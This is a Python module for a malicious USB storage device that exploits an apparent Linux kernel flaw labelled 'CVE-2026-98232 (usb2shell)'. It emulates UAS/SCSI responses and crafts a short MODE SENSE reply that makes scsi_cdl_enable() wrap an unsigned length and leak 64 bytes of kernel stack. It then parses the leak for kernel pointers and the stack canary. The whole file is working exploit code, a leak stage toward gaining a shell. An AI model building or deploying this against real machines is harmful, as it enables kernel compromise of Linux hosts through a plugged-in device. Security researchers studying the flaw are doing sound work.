#!/usr/bin/env python3
"""UAS + malicious SCSI target logic for CVE-2026-98232 (usb2shell).

No Facedancer / hardware dependency: everything here is pure byte handling so
it can be unit-tested offline and reused by the device script.

The trick, in one paragraph: the device answers MODE SENSE(6/10) for page
0x0a/subpage 0xf2 with a *total length* smaller than header + block descriptor
length.  scsi_cdl_enable() in the Linux SCSI core subtracts those unsigned and
wraps, so its 64-byte stack buffer is treated as 64 bytes of valid data starting
at `buf + header + block_descriptor`, which is outside the buffer.  The kernel
then sends those 64 bytes back to us in the MODE SELECT parameter list.
"""

from __future__ import annotations

import struct
from dataclasses import dataclass, field

# UAS information-unit ids (include/linux/usb/uas.h)
IU_ID_COMMAND = 0x01
IU_ID_STATUS = 0x03
IU_ID_RESPONSE = 0x04
IU_ID_READ_READY = 0x06
IU_ID_WRITE_READY = 0x07

# Linux treats response_code 0x08 (RC_TMF_SUCCEEDED) as "command good".
UA_RESPONSE_GOOD = 0x08

COMMAND_IU_SIZE = 32  # 16-byte IU header + 16-byte CDB

# SCSI status / sense
SCSI_STATUS_GOOD = 0x00
SCSI_STATUS_CHECK_CONDITION = 0x02

# Transfer lengths larger than this are answered with CHECK CONDITION instead
# of pushing a huge amount of zeros through the FD21C CONTROL link.
MAX_DATA_IN = 32768

SENSE_ILLEGAL_REQUEST = bytes([
    0x70, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x0A,
    0x00, 0x00, 0x00, 0x00, 0x20, 0x00, 0x00, 0x00, 0x00, 0x00,
])

SENSE_NONE = bytes(18)


def _u16(data: bytes, offset: int) -> int:
    return struct.unpack_from(">H", data, offset)[0]


def _u32(data: bytes, offset: int) -> int:
    return struct.unpack_from(">I", data, offset)[0]


def _be16(value: int) -> bytes:
    return struct.pack(">H", value & 0xFFFF)


def _be32(value: int) -> bytes:
    return struct.pack(">I", value & 0xFFFFFFFF)


def _be64(value: int) -> bytes:
    return struct.pack(">Q", value & 0xFFFFFFFFFFFFFFFF)


@dataclass
class ScsiResult:
    """What to do for one CDB."""

    data: bytes = b""
    out_len: int = 0
    status: int = SCSI_STATUS_GOOD
    sense: bytes = SENSE_NONE
    mode_select: bool = False
    header_len: int = 0
    note: str = ""


@dataclass
class Leak:
    """Decoded MODE SELECT parameter list."""

    header_len: int
    payload: bytes                       # exactly the 64 bytes from the kernel
    addresses: list = field(default_factory=list)   # [(offset, value)]
    canaries: list = field(default_factory=list)    # [(offset, value)]
    canary_offset: int | None = None
    canary: int = 0

    def pointer_rows(self):
        return [(offset, value) for offset, value in self.addresses]


def parse_command_iu(iu: bytes):
    """Return (tag, cdb) for a UAS Command IU, or None if malformed."""

    if len(iu) < COMMAND_IU_SIZE or iu[0] != IU_ID_COMMAND:
        return None
    tag = _u16(iu, 2)
    return tag, iu[16:32]


def read_ready_iu(tag: int) -> bytes:
    return struct.pack(">BBH", IU_ID_READ_READY, 0, tag & 0xFFFF)


def write_ready_iu(tag: int) -> bytes:
    return struct.pack(">BBH", IU_ID_WRITE_READY, 0, tag & 0xFFFF)


def response_iu(tag: int, code: int = UA_RESPONSE_GOOD) -> bytes:
    return bytes([IU_ID_RESPONSE, 0, (tag >> 8) & 0xFF, tag & 0xFF, 0, 0, 0, code])


def status_iu(tag: int, sense: bytes) -> bytes:
    """STATUS IU carrying sense data (used for CHECK CONDITION)."""

    sense = (sense + bytes(18))[:18]
    return (
        bytes([IU_ID_STATUS, 0, (tag >> 8) & 0xFF, tag & 0xFF, 0, 0,
               SCSI_STATUS_CHECK_CONDITION]) + bytes(7) + _be16(len(sense)) + sense
    )


def xfer_len(cdb: bytes) -> int:
    """Data-transfer length implied by a CDB (big endian, per SCSI)."""

    opcode = cdb[0]
    if opcode == 0x12:
        return _u16(cdb, 3)
    if opcode == 0x1A:
        return cdb[4]
    if opcode == 0x5A:
        return _u16(cdb, 7)
    if opcode == 0xA3:
        return _u32(cdb, 6)
    if opcode == 0x25:
        return 8
    if opcode == 0x9E:
        return 32
    if opcode == 0xA0:
        return _u32(cdb, 6) or 16
    if opcode == 0x23:
        return 12
    if opcode == 0x03:
        return cdb[4] or 18
    if opcode == 0x28:
        return _u16(cdb, 7) * 512
    if opcode == 0x88:
        return _u32(cdb, 10) * 512
    if opcode == 0x15:
        return cdb[4]
    if opcode == 0x55:
        return _u16(cdb, 7)
    if opcode == 0x2A:
        return _u16(cdb, 7) * 512
    if opcode == 0x8A:
        return _u32(cdb, 10) * 512
    return 0


def is_data_in(opcode: int) -> bool:
    return opcode in (0x03, 0x12, 0x1A, 0x5A, 0x9E, 0xA0, 0xA3, 0x23, 0x25,
                      0x28, 0x88)


def _inquiry(cdb: bytes, dlen: int) -> ScsiResult:
    if cdb[1] & 0x01:                       # EVPD
        page = cdb[2]
        alloc = _u16(cdb, 3)
        if page == 0x00:
            body = bytes([0x00, 0x00, 0x00, 0x02, 0x00, 0x89])
        elif page == 0x89:                  # ATA Information VPD
            body = bytes([0x89, 0x89, 0x00, 0x1C]) + bytes(0x1C)
        elif page == 0x80:
            body = bytes([0x80, 0x80, 0x00, 0x08]) + b"USB2SHEL"
        else:
            body = bytes([page & 0xFF, page & 0xFF, 0x00, 0x00])
        data = (body + bytes(max(0, alloc - len(body))))[:alloc]
        return ScsiResult(data=data, note=f"INQUIRY EVPD page 0x{page:02x}")

    body = bytearray(36)
    body[0] = 0x00                          # direct-access block device
    body[1] = 0x80                          # removable
    body[2] = 0x07                          # SPC-5 -> scsi_level 8
    body[3] = 0x02                          # response data format
    body[4] = 0x1F                          # additional length
    body[8:16] = b"USB2SHL "
    body[16:32] = b"USBSHELL LEAK   "
    body[32:36] = b"0001"
    return ScsiResult(data=bytes(body), note="INQUIRY standard (SPC-5, ATA VPD listed)")


def _mode_sense(cdb: bytes, dlen: int, bd6: int, bd10: int,
                target_offset: int) -> ScsiResult:
    opcode = cdb[0]
    page = cdb[2] & 0x3F
    subpage = cdb[3]
    alloc = cdb[4] if opcode == 0x1A else _u16(cdb, 7)
    if alloc == 0 or alloc > 512:
        alloc = 64

    if page == 0x0A and subpage == 0xF2:
        if target_offset >= 0:
            bd = (target_offset - 8) if opcode == 0x1A else (target_offset - 12)
            bd = max(0, min(bd, 255 if opcode == 0x1A else 65535))
        else:
            bd = bd6 if opcode == 0x1A else bd10
        resp = bytearray(64)
        if opcode == 0x1A:
            # mode data length 0 -> data.length = 1, header_length = 4
            resp[3] = bd & 0xFF
            cursor = 8 + bd
        else:
            # mode data length 0 -> data.length = 2, header_length = 8
            struct.pack_into(">H", resp, 6, bd)
            cursor = 12 + bd
        # Newer 6.12.y short-circuits when the CDL field already holds the
        # requested state; a scan uses enable=false, so make the byte the
        # kernel reads as buf_data[4] non-zero to force MODE SELECT.
        if 0 <= cursor < 64:
            resp[cursor] = 0x01
        note = (f"MODE SENSE({6 if opcode == 0x1A else 10}) page 0x0a/0xf2 "
                f"length=0 bd={bd} (wrap -> len=64)")
        return ScsiResult(data=bytes(resp[:alloc]), note=note)

    if opcode == 0x1A:
        return ScsiResult(data=bytes(4), note=f"MODE SENSE(6) page 0x{page:02x}")
    return ScsiResult(data=bytes(8), note=f"MODE SENSE(10) page 0x{page:02x}")


def scsi_command(cdb: bytes, dlen: int, bd6: int = 55, bd10: int = 51,
                 target_offset: int = -1) -> ScsiResult:
    """Build the device answer for one CDB.  Mirrors poc/usb2shell_gadgetfs.c."""

    opcode = cdb[0]
    dir_in = is_data_in(opcode)
    dlen = max(0, dlen)
    limit = min(dlen, MAX_DATA_IN)

    if opcode == 0x00:                      # TEST UNIT READY
        return ScsiResult(note="TEST UNIT READY")

    if opcode == 0x03:                      # REQUEST SENSE
        return ScsiResult(data=bytes([0x70, 0, 0x05, 0, 0, 0, 0, 10, 0, 0,
                                      0, 0, 0x20, 0, 0, 0, 0, 0]),
                          note="REQUEST SENSE")

    if opcode == 0x12:
        return _inquiry(cdb, dlen)

    if opcode in (0x1A, 0x5A):
        return _mode_sense(cdb, dlen, bd6, bd10, target_offset)

    if opcode in (0x15, 0x55):
        header = 4 if opcode == 0x15 else 8
        return ScsiResult(out_len=dlen, mode_select=True, header_len=header,
                          note=f"MODE SELECT({6 if opcode == 0x15 else 10}) "
                               f"{dlen} bytes, expect 64-byte stack payload")

    if opcode == 0xA3:                      # MAINTENANCE IN / RSOC
        if (cdb[1] & 0x1F) == 0x0C:
            alloc = min(max(limit, 1), 512)
            data = bytearray(alloc)
            data[1] = 0x03 | (1 << 3)       # supported + CDLP=1
            return ScsiResult(data=bytes(data),
                              note=f"REPORT SUPPORTED OPCODES 0x{cdb[3]:02x} -> CDLP=1")
        return ScsiResult(data=bytes(max(limit, 1)), note="MAINTENANCE IN")

    if opcode == 0xA0:                      # REPORT LUNS
        body = _be32(8) + bytes(12)
        return ScsiResult(data=body.ljust(limit, b"\x00")[:limit], note="REPORT LUNS")

    if opcode == 0x23:                      # READ FORMAT CAPACITIES
        body = _be32(8) + _be32(0xFFFF) + bytes([0x02]) + _be16(512)
        return ScsiResult(data=body.ljust(limit, b"\x00")[:limit],
                          note="READ FORMAT CAPACITIES 32 MiB")

    if opcode == 0x25:                      # READ CAPACITY(10)
        return ScsiResult(data=_be32(0xFFFF) + _be32(512), note="READ CAPACITY(10)")

    if opcode == 0x9E:                      # SERVICE ACTION IN(16)
        if (cdb[1] & 0x1F) == 0x10:
            body = _be64(0xFFFF) + _be32(512) + bytes(20)
            return ScsiResult(data=body.ljust(limit, b"\x00")[:limit],
                              note="READ CAPACITY(16)")
        return ScsiResult(status=SCSI_STATUS_CHECK_CONDITION,
                          sense=SENSE_ILLEGAL_REQUEST, note="SERVICE ACTION IN")

    if opcode in (0x28, 0x88):              # READ(10) / READ(16)
        if dlen > MAX_DATA_IN:
            return ScsiResult(status=SCSI_STATUS_CHECK_CONDITION,
                              sense=SENSE_ILLEGAL_REQUEST,
                              note=f"READ {dlen} bytes refused (cap {MAX_DATA_IN})")
        return ScsiResult(data=bytes(limit), note=f"READ({10 if opcode == 0x28 else 16}) "
                                                   f"{limit} bytes")

    if opcode in (0x2A, 0x8A):              # WRITE(10) / WRITE(16)
        return ScsiResult(out_len=dlen, note=f"WRITE({10 if opcode == 0x2A else 16})")

    if opcode in (0x1B, 0x1E, 0x35):        # START STOP / PREVENT / SYNC CACHE
        return ScsiResult(note=f"opcode 0x{opcode:02x}")

    # Unknown command: answer with zero data when a data phase exists, otherwise
    # report CHECK CONDITION so the host stops asking.
    if dlen:
        if dlen > MAX_DATA_IN:
            return ScsiResult(status=SCSI_STATUS_CHECK_CONDITION,
                              sense=SENSE_ILLEGAL_REQUEST,
                              note=f"unknown 0x{opcode:02x} refused")
        return ScsiResult(data=bytes(limit), note=f"unknown 0x{opcode:02x} (zeros)")
    return ScsiResult(status=SCSI_STATUS_CHECK_CONDITION, sense=SENSE_ILLEGAL_REQUEST,
                      note=f"unknown 0x{opcode:02x}")


def decode_leak(payload: bytes, header_len: int) -> Leak:
    """Extract the 64 leaked bytes and classify kernel pointers / canary."""

    body = bytes(payload[header_len:header_len + 64])
    leak = Leak(header_len=header_len, payload=body)

    for offset in range(0, max(0, len(body) - 7)):
        value = struct.unpack_from("<Q", body, offset)[0]
        if (value >> 48) == 0xFFFF and value != 0xFFFFFFFFFFFFFFFF:
            leak.addresses.append((offset, value))
        # A canary is a random 8-byte value whose low byte is zero.  Sliding
        # windows mean the byte just before it can produce a second candidate,
        # so report every match in the first 16 bytes instead of guessing.
        if (offset < 16 and (value & 0xFF) == 0
                and value > 0x100000000 and value != 0xFFFFFFFFFFFFFFFF):
            leak.canaries.append((offset, value))

    if leak.canaries:
        leak.canary_offset, leak.canary = leak.canaries[-1]
    return leak
